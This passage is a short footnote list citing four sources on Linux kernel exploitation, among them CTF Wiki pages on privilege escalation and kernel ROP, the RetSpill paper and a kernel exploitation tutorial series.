2. [Change Self | CTF Wiki](https://ctf-wiki.org/pwn/linux/kernel-mode/aim/privilege-escalation/change-self/) [↩︎](#fnref:2)
3. [利用 pt_regs 构造通用内核 ROP](https://ctf-wiki.org/pwn/linux/kernel-mode/exploitation/rop/ret2ptregs/) [↩︎](#fnref:3)
4. [RetSpill: Igniting User-Controlled Data to Burn Away Linux Kernel Protections](https://dl.acm.org/doi/abs/10.1145/3576915.3623220) [↩︎](#fnref:4)
5. [Learning Linux Kernel Exploitation - Part 3](https://lkmidas.github.io/posts/20210205-linux-kernel-pwn-part-3) [↩︎](#fnref:5)
